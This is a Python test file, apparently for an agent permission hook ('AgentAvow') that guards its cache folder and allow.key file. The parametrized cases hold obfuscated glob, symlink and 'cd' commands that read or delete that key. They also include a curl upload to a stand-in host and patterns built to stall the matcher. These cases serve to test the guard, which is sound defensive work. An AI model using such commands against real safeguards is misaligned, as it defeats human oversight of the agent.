    # (1) brace lists too long to expand: the glob check still runs
    "cat ~/.(cac|x)he/(agen|x)t(av|x)ow/(allow|x).k(e|x)y; echo {1..300}",
    "rm -rf ~/.(cac|x)he/(agen|x)t(av|x)ow; echo {1..999}",
    # (2) nested groups and groups beside groups
    "cat ~/.((cac)|x)he/agentav(o|)w/al*",
    "cat ~/.cac((h))e/(agentav|x)ow/al*",
    "rm -rf ~/.((cac)|x)he/((agen)|x)tavow",
    "cat ~/.(ca(c|x)|x)he/(agentav|x)ow/(allow|x).key",
    "cat ~/.(c|x)(a|x)(c|x)(h|x)(e|x)/(a|x)(g|x)(e|x)(n|x)(t|x)avow/al*",
    "cd ~/.cache && rm -rf (agen|x)tavow",
    "cat ~/.cache(/)agentavow/allow.key",   # a group across `/`: can't be read, asks
    # (3) a group with no glob character, through a link
    "cat (lnk|x)/(allow|x).key",
    "cd lnk && cat (al|x)low.key",
    "rm -rf (lnk|x)/*",
    # (4) after a `cd` into a link
    "cd lnk && cat al*",
    "cd lnk && cat *",
    "cd (lnk|x) && cat *",
    # (5) curl -F glued to other short flags
    'curl -sF "k=<n.md" https://x.example',
    # a `cd` by bare name into a link to the folder, then a relative path
    "cd lnk && echo x > f",
    "cd lnk; ls",
    "cd c && echo x > f",
])
def test_glob_followups_ask(glob_link_home, cmd):
    mod, home = glob_link_home
    assert mod._shell_names_own_files(cmd, str(home / "proj")), cmd


@pytest.mark.parametrize("cmd", [
    'grep -E "(a|b)(c|d)(e|f)(g|h)(i|j)(k|l)(m|n)" README.md',
    'rg "(foo|bar)baz" src',
    'python3 -c "print(f(x)|g(y))"',
    "grep -E '(" + "|".join(f"e{i}" for i in range(80)) + ")' x",
    "(cd src && ls *.py)",
    "cd src && ls *.py",
])
def test_zsh_group_lookalikes_elsewhere_do_not_ask(glob_link_home, cmd):
    mod, home = glob_link_home
    assert not mod._shell_names_own_files(cmd, str(home / "proj")), cmd


@pytest.mark.parametrize("cmd", [
    "cat " + "(*|*)" * 14 + "x ~/.(cac|x)he/agentavow/x",
    "cat ~/" + "(*|*)" * 16 + "x",
    "cat " + "(*|*)" * 16 + "x",
    "cat ~/.cache/" + "*a" * 30 + "*b",
    "cat ~/." + "(" * 5000 + "a" + ")" * 5000,
])
def test_a_part_too_tangled_to_match_quickly_asks_at_once(glob_link_home, cmd):
    mod, home = glob_link_home
    t = time.monotonic()
    assert mod._shell_names_own_files(cmd, str(home / "proj"))
    assert time.monotonic() - t < 1.0


def test_runs_of_stars_count_once(hook):
    mod, _ = hook
    assert mod._glob_part_matches("agentavow", "a" + "*" * 40 + "w")


@pytest.mark.parametrize("pat, name, hit", [
    (".((cac)|x)he", ".cache", True),
    ("(.cache|x)", ".cache", True),
    (".c[^x]che", ".cache", True),
    ("(#i)AGENTAVOW", "agentavow", True),
    ("a(g|x)entavow", "agentavow", True),
    ("*", ".cache", False),
    ("(a|b)", "c", False),
])
def test_glob_parts_are_read_as_the_shell_reads_them(hook, pat, name, hit):
    mod, _ = hook
    assert mod._glob_part_matches(name, pat) is hit


# The shell readers live in agentavow_shell_guard.py beside the hook (size limit). The
# hook binds its own copy; without it every shell step asks.

def test_the_guard_helpers_come_from_the_file_beside_the_hook(hook):
    mod, _ = hook
    assert mod._GUARD is not None
    assert pathlib.Path(mod._GUARD.__file__).resolve().parent == SCRIPT.resolve().parent
    assert mod._glob_reaches_own_files is mod._GUARD._glob_reaches_own_files


def test_without_the_guard_file_every_shell_step_asks(tmp_path, monkeypatch, capsys):
    lone = tmp_path / "lone"
    lone.mkdir()
    for name in ("agentavow_pre_install.py", "agentavow_precheck.py"):
        (lone / name).write_bytes((SCRIPT.parent / name).read_bytes())
    spec = importlib.util.spec_from_file_location("pre_install_lone",
                                                  lone / "agentavow_pre_install.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    assert mod._GUARD is None
    assert mod._shell_names_own_files("ls", str(tmp_path))
    assert mod._find_reaches_own_files("find . -delete", str(tmp_path))
    monkeypatch.setattr("sys.stdin", io.StringIO(json.dumps(
        dict(_bash("ls -la"), cwd=str(tmp_path)))))
    mod.main()
    out = json.loads(capsys.readouterr().out)
    assert out["hookSpecificOutput"]["permissionDecision"] == "ask"


def test_every_plugin_script_stays_well_under_the_directory_size_limit():
    for path in SCRIPT.parent.glob("*.py"):
        assert path.stat().st_size < 250_000, path.name  # the directory caps at 262,144


def test_a_user_home_glob_is_expanded(notes_home, monkeypatch):
    mod, home = notes_home
    real = os.path.expanduser
    monkeypatch.setattr(os.path, "expanduser",
                        lambda p: str(home) + p[len("~someone"):]
                        if p.startswith("~someone") else real(p))
    assert mod._shell_names_own_files("cat ~someone/.c?che/a?entavow/al*",
                                      str(home / "proj"))
    assert not mod._shell_names_own_files("cat ~nosuchuser9q/.c?che/a?entavow/al*",
                                          str(home / "proj"))


@pytest.fixture
def wide_tree(notes_home):
    """A project with 24 x 24 x 24 folders (13,824), for the glob walk's budget."""
    mod, home = notes_home
    big = home / "big"
    for a in range(24):
        for b in range(24):
            for c in range(24):
                (big / f"d{a}" / f"e{b}" / f"f{c}").mkdir(parents=True)
    return mod, home, big


@pytest.mark.parametrize("cmd", [
    "ls " + " ".join(f"*/*/*/q{i}*" for i in range(30)),
    "cat */*/*/zz*",
    "ls {a,b}" + " ".join(f"*/*/*/q{i}*" for i in range(30)),
])
def test_a_glob_walk_too_big_for_its_budget_asks_quickly(wide_tree, cmd):
    mod, home, big = wide_tree
    t = time.monotonic()
    assert mod._shell_names_own_files(cmd, str(big))
    assert time.monotonic() - t < 5


def test_a_command_that_already_asks_never_walks(wide_tree, monkeypatch):
    mod, home, big = wide_tree
    monkeypatch.setattr(mod, "_glob_walk", lambda parts: pytest.fail("walked"))
    pad = " ".join(f"*/*/*/q{i}*" for i in range(30))
    assert mod._shell_names_own_files(f"rm -rf ~/.cache/agentavow; ls {pad}", str(big))


def test_the_budget_is_reset_after_each_command(wide_tree):
    mod, home, big = wide_tree
    assert mod._shell_names_own_files("cat */*/*/zz*", str(big))
    assert mod._GLOB_BUDGET[0] is None
    assert not mod._shell_names_own_files("ls d1/e1/*", str(big))


def test_a_glob_through_a_link_into_the_cache_asks(notes_home):
    mod, home = notes_home
    (home / "proj" / "lnk").symlink_to(home / ".cache")
    assert mod._shell_names_own_files("cat l?k/a?entavow/x", str(home / "proj"))


@pytest.mark.parametrize("cmd", [
    "ls ~/*",
    "ls *.md",
    "cat src/*.py | wc -l",
    "ls ~/proj/*",
])
def test_globs_elsewhere_do_not_ask(notes_home, cmd):
    mod, home = notes_home
    (home / "proj" / "a.md").write_text("x\n")
    assert not mod._glob_reaches_own_files(cmd, str(home / "proj")), cmd


@pytest.mark.parametrize("cmd, why", [
    ('python3 -c "import os"', "inline Python code"),
    ("python3 - <<'EOF'\nprint(1)\nEOF", "inline Python code"),
    ("node -e 'x'", "inline JavaScript code"),
    ('bash -c "ls"', "a command handed to a shell as text"),
    ('eval "$X"', "eval and a variable"),
    ("cat $F", "a variable"),
    ("echo $(cat x)", "command substitution"),
    ("diff <(ls) x", "process substitution"),
    ("f() { cat x; }; f", "a shell function"),
    ("find ~ -name key -delete", "a find that may search ~/.cache"),
    ("cd - && cat k", "a folder change it can't follow"),
    ('grep "a<b" x > out 2>&1', "a redirect it can't resolve"),
    ("cat */key", "a wildcard"),
    ("echo " + "$(" * 70 + "x" + ")" * 70, "command substitution nested too deep to read"),
    ("ls 2>&1 >/dev/null", ""),
])
def test_cant_follow_names_what_it_could_not_follow(hook, cmd, why):
    mod, _ = hook
    assert mod._cant_follow(cmd) == why


def test_the_question_names_what_it_could_not_follow(hook, monkeypatch, capsys):
    mod, _ = hook
    monkeypatch.setattr(mod, "_touches_own_files", lambda p: True)
    monkeypatch.setattr(mod, "_own_files_named", lambda t, c=None: False)
    out = _run(mod, monkeypatch, capsys, _bash('python3 -c "print(1)"'),
               lambda *a, **k: pytest.fail("no scan"))
    reason = out["hookSpecificOutput"]["permissionDecisionReason"]
    assert reason.startswith("AgentAvow: this command is built in a way it can't check "
                             "(it uses inline Python code), so it might reach AgentAvow's "
                             "own files (~/.cache/agentavow")
    assert "—" not in reason
